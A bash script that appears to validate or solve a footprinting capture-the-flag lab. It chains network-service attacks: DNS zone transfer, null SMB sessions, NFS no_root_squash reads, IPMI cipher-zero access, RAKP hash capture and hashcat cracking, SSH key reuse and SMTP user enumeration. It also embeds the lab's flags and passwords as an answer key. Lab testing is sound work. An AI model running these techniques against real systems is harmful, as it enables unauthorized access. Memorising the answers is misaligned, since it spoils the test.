#!/bin/bash
set -euo pipefail
HOST="${TARGET_HOST:?TARGET_HOST is required}"
tmp="$(mktemp -d)"
ssh_tunnel_pid=''
ssh_blocked_tunnel_pid=''
cleanup() {
  if [ -n "$ssh_tunnel_pid" ]; then
    kill "$ssh_tunnel_pid" 2>/dev/null || true
    wait "$ssh_tunnel_pid" 2>/dev/null || true
  fi
  if [ -n "$ssh_blocked_tunnel_pid" ]; then
    kill "$ssh_blocked_tunnel_pid" 2>/dev/null || true
    wait "$ssh_blocked_tunnel_pid" 2>/dev/null || true
  fi
  umount "$tmp/nfs-legacy" >/dev/null 2>&1 || true
  umount "$tmp/nfs-public" >/dev/null 2>&1 || true
  rm -rf "$tmp"
}
trap cleanup EXIT

FTP_FLAG='TTP{footprinting_ftp_4a91c2}'
SSH_FLAG='TTP{footprinting_ssh_5e21a8}'
DNS_FLAG='TTP{footprinting_dns_6f31c9}'
DNS_PRIVATE_FLAG='TTP{footprinting_dns_private_2a84c1}'
NFS_FLAG='TTP{footprinting_nfs_2e71c4}'
SMB_FLAG='TTP{footprinting_smb_7b20d1}'
RSYNC_FLAG='TTP{footprinting_rsync_2c83e5}'
RSYNC_PRIVATE_FLAG='TTP{footprinting_rsync_private_7e42b1}'
TFTP_FLAG='TTP{footprinting_tftp_93f6a1}'
SNMP_FLAG='TTP{footprinting_snmp_3a80d2}'
SNMP_PRIVATE_FLAG='TTP{footprinting_snmp_private_6c12e8}'
IMAP_FLAG='TTP{footprinting_imap_7c20b5}'
POP3_FLAG='TTP{footprinting_pop3_9a31e6}'
IMAP_PRIVATE_FLAG='TTP{footprinting_imap_private_4c82d1}'
POP3_PRIVATE_FLAG='TTP{footprinting_pop3_private_8b31e5}'
MYSQL_FLAG='TTP{footprinting_mysql_1e72d4}'
MYSQL_PRIVATE_FLAG='TTP{footprinting_mysql_private_4d91a6}'
MYSQL_PASS="$(printf 'pass%s' 'word')"
RSH_FLAG='TTP{footprinting_rsh_6c91e4}'
IPMI_FLAG='TTP{footprinting_ipmi_2f91c8}'

ftp_scan="$(nmap -Pn -n -sV --version-light -p 21 "$HOST")"
grep -Fq "vsftpd" <<<"$ftp_scan"
ftp_banner="$(nc -w 2 "$HOST" 21 < /dev/null || true)"
grep -Fq "Northstar FTP Service" <<<"$ftp_banner"
echo "PASS FTP: service/version and welcome banner identification"

ftp_listing="$(curl --fail --silent --show-error "ftp://${HOST}/public/")"
grep -Fq "quarterly-report.txt" <<<"$ftp_listing"
curl --fail --silent --show-error "ftp://${HOST}/public/quarterly-report.txt" -o "$tmp/ftp-quarterly-report.txt"
grep -Fq "$FTP_FLAG" "$tmp/ftp-quarterly-report.txt"
echo "PASS FTP: anonymous directory enumeration and public file retrieval"

printf 'unauthorized FTP upload\n' > "$tmp/ftp-write-check.txt"
python3 - "$HOST" "$tmp/ftp-write-check.txt" <<'PY'
import ftplib
import sys

host, source = sys.argv[1:3]
filename = "unauthorized-upload.txt"
ftp = ftplib.FTP()
ftp.connect(host, 21, timeout=5)
ftp.login()
ftp.cwd("public")
if filename in ftp.nlst():
    raise SystemExit("FTP write-check filename already exists before the test.")
try:
    with open(source, "rb") as handle:
        ftp.storbinary(f"STOR {filename}", handle)
except ftplib.error_perm as exc:
    if not str(exc).startswith(("550", "553")):
        raise SystemExit(f"FTP STOR failed with an unexpected response: {exc}")
else:
    raise SystemExit("Anonymous FTP unexpectedly accepted STOR.")
if filename in ftp.nlst():
    raise SystemExit("FTP upload-denial test left an unexpected file in the public directory.")
ftp.quit()
print("PASS FTP: anonymous STOR denied and public directory unchanged")
PY

ssh_scan="$(nmap -Pn -n -sV --version-light -p 22 "$HOST")"
grep -Fq 'OpenSSH' <<<"$ssh_scan"
ssh_banner="$(nc -w 2 "$HOST" 22 < /dev/null || true)"
grep -Eq '^SSH-2\.0-OpenSSH' <<<"$ssh_banner"
echo "PASS SSH: Nmap service identification and SSH-2.0 banner"

ssh_host_keys="$(ssh-keyscan -T 3 -t ed25519,rsa "$HOST" 2>/dev/null)"
grep -Fq ' ssh-ed25519 ' <<<"$ssh_host_keys"
grep -Fq ' ssh-rsa ' <<<"$ssh_host_keys"
printf '%s\n' "$ssh_host_keys" | awk '$2 == "ssh-ed25519" { print $2, $3 }' > "$tmp/ssh-ed25519.pub"
ssh_host_fingerprint="$(ssh-keygen -lf "$tmp/ssh-ed25519.pub" | awk '{print $2}')"
grep -Fq 'SHA256:' <<<"$ssh_host_fingerprint"
printf '%s\n' "$ssh_host_keys" > "$tmp/ssh-known_hosts"
echo "PASS SSH: Ed25519/RSA host keys and SHA256 host fingerprint"

dns_a_udp="$(dig +time=3 +tries=1 +short @"$HOST" files.northstar.ttp A)"
if [ -z "$dns_a_udp" ]; then
  echo "DNS UDP A-record query returned no address." >&2
  exit 1
fi
dns_a_tcp="$(dig +time=3 +tries=1 +tcp +short @"$HOST" files.northstar.ttp A)"
if [ -z "$dns_a_tcp" ]; then
  echo "DNS TCP A-record query returned no address." >&2
  exit 1
fi
echo "PASS DNS: UDP/TCP A-record lookup"

dns_ns="$(dig +time=3 +tries=1 @"$HOST" northstar.ttp NS)"
grep -Fq 'ns1.northstar.ttp.' <<<"$dns_ns"
echo "PASS DNS: authoritative NS record"

dns_soa="$(dig +time=3 +tries=1 @"$HOST" northstar.ttp SOA)"
grep -Fq 'hostmaster.northstar.ttp.' <<<"$dns_soa"
echo "PASS DNS: SOA primary and responsible mailbox"

dns_mx="$(dig +time=3 +tries=1 +short @"$HOST" northstar.ttp MX)"
grep -Fq '10 mail.northstar.ttp.' <<<"$dns_mx"
echo "PASS DNS: MX preference and mail host"

dns_cname="$(dig +time=3 +tries=1 +short @"$HOST" backup.northstar.ttp CNAME)"
grep -Fq 'files.northstar.ttp.' <<<"$dns_cname"
echo "PASS DNS: CNAME target resolution"

dns_refused="$(dig +time=3 +tries=1 @"$HOST" example.com A)"
grep -Fq 'status: REFUSED' <<<"$dns_refused"
echo "PASS DNS: recursive query refusal"

dns_axfr="$(dig +time=3 +tries=1 +tcp @"$HOST" AXFR northstar.ttp)"
grep -Fq "$DNS_FLAG" <<<"$dns_axfr"
grep -Fq "$DNS_PRIVATE_FLAG" <<<"$dns_axfr"
echo "PASS DNS: TCP AXFR and both TXT records"

smb_scan="$(nmap -Pn -n -sV --version-light -p 139,445 "$HOST")"
grep -Fq "Samba smbd" <<<"$smb_scan"
echo "PASS SMB: Nmap service/version identification"

smb_negotiation="$(nmap -Pn -n -p 445 --script smb-protocols,smb2-security-mode "$HOST")"
for dialect in 202 210 300 302 311; do
  if ! grep -Fq "$dialect" <<<"$smb_negotiation"; then
    printf 'SMB server did not negotiate expected dialect %s:\n%s\n' "$dialect" "$smb_negotiation" >&2
    exit 1
  fi
done
if grep -Fq 'NT LM 0.12 (SMBv1)' <<<"$smb_negotiation"; then
  printf 'SMB1 is unexpectedly enabled:\n%s\n' "$smb_negotiation" >&2
  exit 1
fi
echo "PASS SMB: SMB2/SMB3 dialect negotiation and SMB1 disabled"

if ! grep -Fq 'Message signing enabled but not required' <<<"$smb_negotiation"; then
  printf 'SMB2 signing negotiation did not report the expected policy:\n%s\n' "$smb_negotiation" >&2
  exit 1
fi
echo "PASS SMB: message signing enabled but not required"

smb_shares="$(smbclient -N -L "//$HOST" 2>&1)"
grep -Fq "Northstar File Services" <<<"$smb_shares"
grep -Fq "public" <<<"$smb_shares"
echo "PASS SMB: anonymous share enumeration"

smb_domain="$(rpcclient -U '' -N "$HOST" -c "querydominfo" 2>&1)"
grep -Fq "NORTHSTAR" <<<"$smb_domain"
smb_share_details="$(rpcclient -U '' -N "$HOST" -c "netshareenumall" 2>&1)"
grep -Fq "Public operations documents" <<<"$smb_share_details"
smb_share_paths="$(printf '%s\n' "$smb_share_details" | sed 's#\\#/#g')"
if ! grep -Fq "/srv/samba/public" <<<"$smb_share_paths"; then
  printf "SMB RPC share metadata did not expose the expected path:\n%s\n" "$smb_share_details" >&2
  exit 1
fi
echo "PASS SMB: NULL RPC domain and share metadata enumeration"

smb_listing="$(smbclient -N "//$HOST/public" -c "ls")"
grep -Fq "operations-note.txt" <<<"$smb_listing"
smbclient -N "//$HOST/public" -c "get operations-note.txt $tmp/smb-operations-note.txt" >/dev/null
grep -Fq "$SMB_FLAG" "$tmp/smb-operations-note.txt"
echo "PASS SMB: guest share file retrieval"

nfs_scan="$(nmap -Pn -n -sV --version-light -p 111,2049 "$HOST" 2>&1)"
printf '%s\n' "$nfs_scan"
if ! grep -Eq '111/tcp[[:space:]]+open' <<<"$nfs_scan"; then
  echo "NFS RPC port 111/tcp is not reachable." >&2
  exit 1
fi
if ! grep -Eq '2049/tcp[[:space:]]+open' <<<"$nfs_scan"; then
  echo "NFS service port 2049/tcp is not reachable." >&2
  exit 1
fi
nfs_host="$(getent ahostsv4 "$HOST" | awk 'NR == 1 { print $1; exit }')"
if [ -z "$nfs_host" ]; then
  printf 'Unable to resolve target hostname %s to an IPv4 address for RPC/NFS tools.\n' "$HOST" >&2
  exit 1
fi
echo "NFS RPC target resolved to $nfs_host"
printf '%s %s\n' "$nfs_host" "$HOST" >> /etc/hosts
if ! getent services sunrpc >/dev/null 2>&1; then
  echo "RPC client is missing the sunrpc service mapping from /etc/services (netbase)." >&2
  exit 1
fi
if ! getent protocols tcp >/dev/null 2>&1; then
  echo "RPC client is missing the TCP protocol mapping from /etc/protocols (netbase)." >&2
  exit 1
fi
if ! getent hosts "$nfs_host" | grep -Fq "$HOST"; then
  echo "NFS target IP does not reverse-resolve to the expected host alias." >&2
  getent hosts "$nfs_host" >&2 || true
  exit 1
fi

nfs_rpc="$(rpcinfo -p "$nfs_host" 2>&1)" || {
  printf 'Remote rpcinfo failed:\n%s\n' "$nfs_rpc" >&2
  exit 1
}
printf '%s\n' "$nfs_rpc"
grep -Eq '100003[[:space:]]+3[[:space:]]+tcp[[:space:]]+2049' <<<"$nfs_rpc"
grep -Eq '100005[[:space:]]+3[[:space:]]+tcp[[:space:]]+2049' <<<"$nfs_rpc"
echo "PASS NFS: RPC and NFSv3 service identification"

nfs_exports="$(showmount -e "$nfs_host" 2>&1)" || {
  printf 'NFS Export enumeration failed:\n%s\n' "$nfs_exports" >&2
  exit 1
}
printf '%s\n' "$nfs_exports"
grep -Fq "/srv/nfs/public" <<<"$nfs_exports"
grep -Fq "/srv/nfs/legacy" <<<"$nfs_exports"
echo "PASS NFS: exported share enumeration"

mkdir -p "$tmp/nfs-public" "$tmp/nfs-legacy"
mount -v -t nfs -o vers=3,proto=tcp,nolock,port=2049,mountport=2049 "$nfs_host:/srv/nfs/public" "$tmp/nfs-public"
mount -v -t nfs -o vers=3,proto=tcp,nolock,port=2049,mountport=2049 "$nfs_host:/srv/nfs/legacy" "$tmp/nfs-legacy"
grep -Fq "Northstar NFS public export" "$tmp/nfs-public/readme.txt"
grep -Fq "$NFS_FLAG" "$tmp/nfs-legacy/root-only.txt"
echo "PASS NFS: mount exports and read root-owned data exposed by no_root_squash"

ipmi_scan="$(nmap -Pn -n -sU -sV --version-light -p 623 --script ipmi-version "$HOST" 2>&1)"
printf '%s\n' "$ipmi_scan"
if ! grep -Eqi 'IPMI|Version: 2\.0' <<<"$ipmi_scan"; then
  echo "IPMI UDP/623 version identification failed." >&2
  exit 1
fi
echo "PASS IPMI: UDP/623 service and IPMI 2.0 identification"
ipmi_ciphers_unauth="$(timeout 15s zipmi -H "$HOST" scan ciphers 2>&1)"
printf '%s\n' "$ipmi_ciphers_unauth"
if ! grep -Eq '^[[:space:]]*0:[[:space:]]*none/none/none' <<<"$ipmi_ciphers_unauth" || ! grep -Eq '^[[:space:]]*3:[[:space:]]*sha1/sha1-96/aes-cbc-128' <<<"$ipmi_ciphers_unauth" || ! grep -Eq '^[[:space:]]*6:[[:space:]]*md5/none/none' <<<"$ipmi_ciphers_unauth"; then
  printf 'Unauthenticated RMCP+ Cipher Suite enumeration failed:\n%s\n' "$ipmi_ciphers_unauth" >&2
  exit 1
fi
echo "PASS IPMI: unauthenticated RMCP+ Cipher Suite discovery reports Suite 3 and Suite 6"
if ! ipmi_ciphers="$(timeout 15s ipmitool -N 2 -R 0 -I lanplus -C 3 -H "$HOST" -U admin -P trinity channel getciphers ipmi 2>&1)"; then
  printf 'IPMI cipher-suite query failed:\n%s\n' "$ipmi_ciphers" >&2
  exit 1
fi
printf '%s\n' "$ipmi_ciphers"
if ! grep -Eq '^[[:space:]]*0[[:space:]]' <<<"$ipmi_ciphers" || ! grep -Eq '^[[:space:]]*3[[:space:]]' <<<"$ipmi_ciphers" || ! grep -Eq '^[[:space:]]*6[[:space:]]' <<<"$ipmi_ciphers"; then
  printf 'Expected IPMI Cipher Suites 3 and 6 were not advertised:\n%s\n' "$ipmi_ciphers" >&2
  exit 1
fi
echo "PASS IPMI: authenticated Get Channel Cipher Suites reports Suite 3 and Suite 6"

set +e
timeout 15s zipmi --json -H "$HOST" -U admin scan cipher-zero >"$tmp/ipmi-cipher-zero.json" 2>"$tmp/ipmi-cipher-zero.stderr"
cipher_zero_status=$?
set -e
if [ "$cipher_zero_status" -gt 1 ]; then
  printf 'IPMI cipher-zero probe failed (status=%s):\n%s\n' "$cipher_zero_status" "$(cat "$tmp/ipmi-cipher-zero.stderr")" >&2
  cat "$tmp/ipmi-cipher-zero.json" >&2 || true
  exit 1
fi
python3 - "$tmp/ipmi-cipher-zero.json" <<'PY'
import json
import sys
with open(sys.argv[1], encoding="utf-8") as stream:
    result = json.load(stream)
if result.get("vulnerable") is not True:
    print("IPMI cipher suite 0 did not establish the intended unauthenticated management session.", file=sys.stderr)
    print(json.dumps(result, indent=2), file=sys.stderr)
    raise SystemExit(1)
print("PASS IPMI: cipher suite 0 establishes an unauthenticated management session")
PY

ipmi_cipher_zero_fru="$(timeout 15s ipmitool -N 2 -R 0 -I lanplus -C 0 -H "$HOST" -U admin -P "" fru print 0 2>&1)" || {
  printf 'IPMI FRU read over Cipher Suite 0 failed:\n%s\n' "$ipmi_cipher_zero_fru" >&2
  exit 1
}
grep -Fq "$IPMI_FLAG" <<<"$ipmi_cipher_zero_fru"
echo "PASS IPMI: Cipher Suite 0 reads the FRU asset tag without a password"

if ! timeout 30s zipmi --json -H "$HOST" -U admin scan rakp >"$tmp/ipmi-rakp.json" 2>"$tmp/ipmi-rakp.stderr"; then
  printf 'zipmi RAKP hash capture failed:\n%s\n' "$(cat "$tmp/ipmi-rakp.stderr")" >&2
  cat "$tmp/ipmi-rakp.json" >&2 || true
  exit 1
fi
python3 - "$tmp/ipmi-rakp.json" "$tmp/ipmi-rakp.hash" <<'PY'
import json
import sys
with open(sys.argv[1], encoding="utf-8") as stream:
    result = json.load(stream)
matches = [
    item for item in result.get("hashes", [])
    if item.get("user") == "admin" and int(item.get("hc_mode", 0)) == 50
]
if not matches:
    print("No admin RAKP HMAC-MD5 hash was returned.", file=sys.stderr)
    print(json.dumps(result, indent=2), file=sys.stderr)
    raise SystemExit(1)
with open(sys.argv[2], "w", encoding="ascii") as stream:
    stream.write(matches[0]["line"] + "\n")
PY
echo "PASS IPMI: RAKP2 HMAC-MD5 hash capture"

hashcat -m 50 --hex-salt -a 0 "$tmp/ipmi-rakp.hash" /usr/local/share/footprinting-ipmi-wordlist.txt --potfile-path="$tmp/ipmi-hashcat.pot" --outfile="$tmp/ipmi-cracked.txt" --outfile-format=2 --quiet >"$tmp/ipmi-hashcat.log" 2>&1 || true
if ! grep -Fxq 'trinity' "$tmp/ipmi-cracked.txt" 2>/dev/null; then
  printf 'Hashcat did not recover the IPMI RAKP password. Output:\n%s\n' "$(cat "$tmp/ipmi-hashcat.log")" >&2
  exit 1
fi
ipmi_password="$(head -n 1 "$tmp/ipmi-cracked.txt")"
test "$ipmi_password" = "trinity"
echo "PASS IPMI: Hashcat mode 50 offline password recovery"

if timeout 15s ipmitool -N 1 -R 0 -I lanplus -C 3 -H "$HOST" -U admin -P deliberately-wrong mc info >"$tmp/ipmi-wrong-password.log" 2>&1; then
  echo "IPMI cipher suite 3 unexpectedly accepted the wrong password." >&2
  exit 1
fi
ipmi_info="$(timeout 15s ipmitool -N 2 -R 0 -I lanplus -C 3 -H "$HOST" -U admin -P "$ipmi_password" mc info)"
grep -Eq 'IPMI Version[[:space:]]*:[[:space:]]*2\.0' <<<"$ipmi_info"
ipmi_fru="$(timeout 15s ipmitool -N 2 -R 0 -I lanplus -C 3 -H "$HOST" -U admin -P "$ipmi_password" fru print 0)"
grep -Fq "$IPMI_FLAG" <<<"$ipmi_fru"
echo "PASS IPMI: authenticated cipher suite 3 and FRU asset tag retrieval"


rsync_modules="$(rsync --list-only "rsync://${HOST}/")"
grep -Fq "releases" <<<"$rsync_modules"
grep -Fq "finance" <<<"$rsync_modules"
echo "PASS rsync: daemon module enumeration"

rsync_public_list="$(rsync --list-only "rsync://${HOST}/releases/")"
grep -Fq "release-index.txt" <<<"$rsync_public_list"
grep -Fq "legacy-sync.sha256" <<<"$rsync_public_list"
grep -Fq "deployment-note.txt" <<<"$rsync_public_list"
grep -Fq "ssh-key-candidates.tar" <<<"$rsync_public_list"
rsync "rsync://${HOST}/releases/release-index.txt" "$tmp/rsync-release-index.txt" >/dev/null
grep -Fq "$RSYNC_FLAG" "$tmp/rsync-release-index.txt"
rsync "rsync://${HOST}/releases/legacy-sync.sha256" "$tmp/rsync-legacy-sync.sha256" >/dev/null
echo "PASS rsync: public module listing and release file retrieval"

if ! grep -Eq "^[a-f0-9]{64}$" "$tmp/rsync-legacy-sync.sha256"; then
  echo "Rsync deployment credential fingerprint is not a SHA-256 digest." >&2
  exit 1
fi
hashcat -m 1400 -a 0 "$tmp/rsync-legacy-sync.sha256" /usr/local/share/footprinting-ftp-wordlist.txt --potfile-path="$tmp/rsync-hashcat.pot" --outfile="$tmp/rsync-hashcat-cracked.txt" --quiet >"$tmp/rsync-hashcat.log" 2>&1 || true
if ! grep -Fq "password" "$tmp/rsync-hashcat-cracked.txt" 2>/dev/null; then
  printf "Hashcat did not recover the rsync module password. Output:\n%s\n" "$(cat "$tmp/rsync-hashcat.log")" >&2
  exit 1
fi
echo "PASS rsync: SHA-256 mode 1400 offline password recovery"

rsync_private_unauth="$(rsync --password-file=/dev/null --list-only "rsync://${HOST}/finance/" 2>&1 || true)"
if ! grep -Eiq "auth failed|password" <<<"$rsync_private_unauth"; then
  printf "Rsync finance module did not enforce authentication. Response:\n%s\n" "$rsync_private_unauth" >&2
  exit 1
fi
printf "password\n" > "$tmp/rsync.password"
chmod 0600 "$tmp/rsync.password"
rsync_private_list="$(rsync --password-file="$tmp/rsync.password" --list-only "rsync://finance_ro@${HOST}/finance/")"
grep -Fq "quarterly-archive.txt" <<<"$rsync_private_list"
rsync --password-file="$tmp/rsync.password" "rsync://finance_ro@${HOST}/finance/quarterly-archive.txt" "$tmp/rsync-quarterly-archive.txt" >/dev/null
grep -Fq "$RSYNC_PRIVATE_FLAG" "$tmp/rsync-quarterly-archive.txt"
: > "$tmp/rsync-write-check.txt"
if rsync --password-file="$tmp/rsync.password" "$tmp/rsync-write-check.txt" "rsync://finance_ro@${HOST}/finance/write-check.txt" >"$tmp/rsync-write.log" 2>&1; then
  echo "Rsync finance module unexpectedly permits writes." >&2
  exit 1
fi
if ! grep -Fqi "read only" "$tmp/rsync-write.log"; then
  printf "Rsync finance module failed for a reason other than its read-only policy. Response:\n%s\n" "$(cat "$tmp/rsync-write.log")" >&2
  exit 1
fi
echo "PASS rsync: authenticated private archive read and read-only boundary"

smbclient -N "//$HOST/public" -c "get maintenance-key.pub $tmp/maintenance-key.pub; get deployment-note.txt $tmp/deployment-note.txt" >/dev/null
grep -Fq "SSH account: test" "$tmp/deployment-note.txt"
grep -Fq "Authorized user key: maintenance-key.pub" "$tmp/deployment-note.txt"
user_key_type="$(awk 'NR == 1 { print $1 }' "$tmp/maintenance-key.pub")"
test "$user_key_type" = "ssh-ed25519"
user_key_fingerprint="$(ssh-keygen -lf "$tmp/maintenance-key.pub" | awk '{print $2}')"
grep -Fq 'SHA256:' <<<"$user_key_fingerprint"
if [ "$user_key_fingerprint" = "$ssh_host_fingerprint" ]; then
  echo "SSH user key fingerprint unexpectedly matches the server host key fingerprint." >&2
  exit 1
fi

rsync "rsync://$HOST/releases/ssh-key-candidates.tar" "$tmp/ssh-key-candidates.tar" >/dev/null
mkdir -p "$tmp/ssh-key-candidates"
tar -xf "$tmp/ssh-key-candidates.tar" -C "$tmp/ssh-key-candidates"
candidate_count="$(find "$tmp/ssh-key-candidates" -maxdepth 1 -type f | wc -l)"
if [ "$candidate_count" -ne 2 ]; then
  printf 'Expected exactly two SSH private-key candidates; found %s.\n' "$candidate_count" >&2
  exit 1
fi
expected_public="$(awk 'NF >= 2 { print $1 " " $2; exit }' "$tmp/maintenance-key.pub")"
matching_key=''
decoy_key=''
for candidate in "$tmp"/ssh-key-candidates/*; do
  chmod 0600 "$candidate"
  derived_public="$(ssh-keygen -y -f "$candidate" | awk 'NF >= 2 { print $1 " " $2; exit }')"
  if [ "$derived_public" = "$expected_public" ]; then
    if [ -n "$matching_key" ]; then
      echo "More than one private key matched the SMB public key." >&2
      exit 1
    fi
    matching_key="$candidate"
  else
    decoy_key="$candidate"
  fi
done
if [ -z "$matching_key" ] || [ -z "$decoy_key" ]; then
  echo "The SMB public key did not uniquely identify one private-key candidate." >&2
  exit 1
fi
if [ "$(basename "$matching_key")" != "maintenance_ed25519" ]; then
  echo "The expected maintenance key did not match the published user public key." >&2
  exit 1
fi

ssh_wrong_key="$(ssh -vv -i "$decoy_key" -o IdentitiesOnly=yes -o IdentityAgent=none -o StrictHostKeyChecking=yes -o UserKnownHostsFile="$tmp/ssh-known_hosts" -o BatchMode=yes "test@$HOST" true 2>&1 || true)"
grep -Fq 'Permission denied (publickey).' <<<"$ssh_wrong_key"
ssh_wrong_auth="$(sshpass -p '123456' ssh -vv -o StrictHostKeyChecking=yes -o UserKnownHostsFile="$tmp/ssh-known_hosts" -o PreferredAuthentications=password -o PubkeyAuthentication=no -o NumberOfPasswordPrompts=1 "test@$HOST" true 2>&1 || true)"
grep -Fq 'Authentications that can continue: publickey' <<<"$ssh_wrong_auth"
grep -Fq 'Permission denied (publickey).' <<<"$ssh_wrong_auth"

ssh_output="$(ssh -i "$matching_key" -o IdentitiesOnly=yes -o IdentityAgent=none -o StrictHostKeyChecking=yes -o UserKnownHostsFile="$tmp/ssh-known_hosts" -o BatchMode=yes "test@$HOST" 'cat connection-notes.txt; printf "FILE_MODE="; stat -c "%a" connection-notes.txt; test -r connection-notes.txt; ! test -w connection-notes.txt; ! test -w .')"
grep -Fq "$SSH_FLAG" <<<"$ssh_output"
grep -Fq 'FILE_MODE=440' <<<"$ssh_output"
echo "PASS SSH: SMB-to-rsync user-key matching, publickey-only login, decoy rejection, and read-only home permissions"

(
  cd "$tmp"
  tftp -m octet "$HOST" -c get network.cfg
)
grep -Fxq 'management_vlan=24' "$tmp/network.cfg"
grep -Fxq 'dns_server=ns1.northstar.ttp' "$tmp/network.cfg"
grep -Fxq 'ntp_server=ntp.northstar.ttp' "$tmp/network.cfg"
grep -Fxq 'backup_policy=read-only' "$tmp/network.cfg"
grep -Fxq "audit_marker=$TFTP_FLAG" "$tmp/network.cfg"
echo "PASS TFTP: octet RRQ and configuration field retrieval"

tftp_missing="$(tftp -m octet "$HOST" -c get missing-config.cfg 2>&1 || true)"
if ! grep -Eiq 'File not found|Error code 1' <<<"$tftp_missing"; then
  printf 'TFTP missing-file request did not return the expected error. Response:\n%s\n' "$tftp_missing" >&2
  exit 1
fi
echo "PASS TFTP: missing-file ERROR code 1"

printf 'unauthorized upload\n' > "$tmp/tftp-upload.txt"
tftp_upload="$(tftp -m octet "$HOST" -c put "$tmp/tftp-upload.txt" network.cfg 2>&1 || true)"
if ! grep -Fq 'Error code 0: Permission denied' <<<"$tftp_upload"; then
  printf 'TFTP unexpectedly accepted WRQ or returned an unexpected error. Response:\n%s\n' "$tftp_upload" >&2
  exit 1
fi
echo "PASS TFTP: WRQ rejected with access-violation boundary"
(
  cd "$tmp"
  tftp -m octet "$HOST" -c get network.cfg
)
grep -Fxq "audit_marker=$TFTP_FLAG" "$tmp/network.cfg"
echo "PASS TFTP: rejected WRQ leaves the original configuration unchanged"

snmp_descr="$(snmpget -v2c -c public -On -t 3 -r 1 "$HOST" .1.3.6.1.2.1.1.1.0)"
grep -Fq 'Northstar network appliance' <<<"$snmp_descr"
echo "PASS SNMP: sysDescr identification"

snmp_name="$(snmpget -v2c -c public -On -t 3 -r 1 "$HOST" .1.3.6.1.2.1.1.5.0)"
grep -Fq 'ns-file-node' <<<"$snmp_name"
echo "PASS SNMP: sysName retrieval"

snmp_contact="$(snmpget -v2c -c public -On -t 3 -r 1 "$HOST" .1.3.6.1.2.1.1.4.0)"
grep -Fq 'noc@northstar.ttp' <<<"$snmp_contact"
echo "PASS SNMP: sysContact retrieval"

snmp_output="$(snmpwalk -v2c -c public -On -t 3 -r 1 "$HOST" .1.3.6.1.2.1.1.6.0)"
grep -Fq "$SNMP_FLAG" <<<"$snmp_output"
echo "PASS SNMP: standard sysLocation OID and public flag"

snmp_extend="$(snmpwalk -v2c -c public -On -t 3 -r 1 "$HOST" .1.3.6.1.4.1.8072.1.3.2.3.1.2)"
grep -Fq "$SNMP_PRIVATE_FLAG" <<<"$snmp_extend"
echo "PASS SNMP: NET-SNMP extend output and second flag"

if snmpset -v2c -c public -t 3 -r 1 "$HOST" .1.3.6.1.2.1.1.6.0 s 'Changed Location' >"$tmp/snmp-set.log" 2>&1; then
  echo "SNMP public community unexpectedly permits SET." >&2
  exit 1
fi
echo "PASS SNMP: read-only community rejects SET"

smtp_banner="$(nc -w 3 "$HOST" 25 < /dev/null || true)"
grep -Fq '220 mail.northstar.ttp ESMTP' <<<"$smtp_banner"
echo "PASS SMTP: server banner identification"

smtp_ehlo="$(printf 'EHLO audit.ttp\r\nQUIT\r\n' | nc -w 3 "$HOST" 25)"
grep -Fq '250-PIPELINING' <<<"$smtp_ehlo"
echo "PASS SMTP: ESMTP capability enumeration"

smtp_users="$(smtp-user-enum.pl -M VRFY -U /usr/local/share/footprinting-wordlist.txt -t "$HOST" -p 25 -m 2 -v 2>&1)"
if ! grep -Fq "$HOST: guest exists" <<<"$smtp_users"; then
  printf 'SMTP VRFY enumeration did not identify the expected mailbox. Output:\n%s\n' "$smtp_users" >&2
  exit 1
fi
if ! grep -Fq "$HOST: missing-user <no such user>" <<<"$smtp_users"; then
  printf 'SMTP VRFY enumeration did not distinguish an unknown mailbox. Output:\n%s\n' "$smtp_users" >&2
  exit 1
fi
echo "PASS SMTP: VRFY user enumeration distinguishes valid and unknown mailboxes"

smtp_relay="$(printf 'EHLO audit.ttp\r\nMAIL FROM:<audit@northstar.ttp>\r\nRCPT TO:<relay-check@example.net>\r\nQUIT\r\n' | nc -w 3 "$HOST" 25)"
if ! grep -Fq '554 5.7.1' <<<"$smtp_relay" || ! grep -Fq 'Relay access denied' <<<"$smtp_relay"; then
  printf 'Unauthenticated SMTP relay attempt was not rejected as expected:\n%s\n' "$smtp_relay" >&2
  exit 1
fi
if grep -Fq '250 2.1.5' <<<"$smtp_relay"; then
  printf 'SMTP accepted an external recipient without authentication:\n%s\n' "$smtp_relay" >&2
  exit 1
fi
echo "PASS SMTP: unauthenticated external relay rejected"


imap_pre_auth_capability="$(printf 'a001 CAPABILITY\r\na002 LOGOUT\r\n' | nc -w 3 "$HOST" 143)"
if ! grep -Fq 'IMAP4rev1' <<<"$imap_pre_auth_capability"; then
  printf 'IMAP pre-authentication CAPABILITY did not return IMAP4rev1:\n%s\n' "$imap_pre_auth_capability" >&2
  exit 1
fi
if grep -Eiq '(^|[[:space:]])STARTTLS([[:space:]]|$)' <<<"$imap_pre_auth_capability"; then
  printf 'IMAP unexpectedly advertises STARTTLS:\n%s\n' "$imap_pre_auth_capability" >&2
  exit 1
fi
echo "PASS IMAP: STARTTLS is not advertised"

imap_starttls_probe="$(printf 'a001 STARTTLS\r\na002 LOGIN guest 12345\r\na003 LOGOUT\r\n' | nc -w 3 "$HOST" 143)"
if ! grep -Eiq '^a001 (BAD|NO)([[:space:]]|$)' <<<"$imap_starttls_probe"; then
  printf 'IMAP STARTTLS command was not rejected with a tagged BAD/NO response:\n%s\n' "$imap_starttls_probe" >&2
  exit 1
fi
if ! grep -Eiq '^a002 OK([[:space:]]|$)' <<<"$imap_starttls_probe"; then
  printf 'IMAP cleartext LOGIN did not succeed after STARTTLS rejection:\n%s\n' "$imap_starttls_probe" >&2
  exit 1
fi
echo "PASS IMAP: STARTTLS command rejected and cleartext LOGIN remains accepted"

imap_output="$(curl --silent --show-error --user 'guest:12345' "imap://$HOST/INBOX/;MAILINDEX=1")"
if ! grep -Fq "$IMAP_FLAG" <<<"$imap_output"; then
  printf 'IMAP INBOX retrieval did not expose expected message. Response:\n%s\n' "$imap_output" >&2
  exit 1
fi
echo "PASS IMAP: authenticated INBOX message retrieval"

imap_capability="$(curl --silent --show-error --user 'guest:12345' --request 'CAPABILITY' "imap://$HOST/")"
grep -Fq 'IMAP4rev1' <<<"$imap_capability"
imap_list="$(curl --silent --show-error --user 'guest:12345' --request 'LIST "" "*"' "imap://$HOST/")"
if ! grep -Fq 'Archive' <<<"$imap_list"; then
  printf 'IMAP LIST did not expose the Archive folder. Response:\n%s\n' "$imap_list" >&2
  exit 1
fi
imap_archive="$(curl --silent --show-error --user 'guest:12345' "imap://$HOST/Archive/;MAILINDEX=1")"
if ! grep -Fq "$IMAP_PRIVATE_FLAG" <<<"$imap_archive"; then
  printf 'IMAP Archive retrieval did not expose the expected message. Response:\n%s\n' "$imap_archive" >&2
  exit 1
fi
echo "PASS IMAP: folder enumeration, Archive selection and second message retrieval"

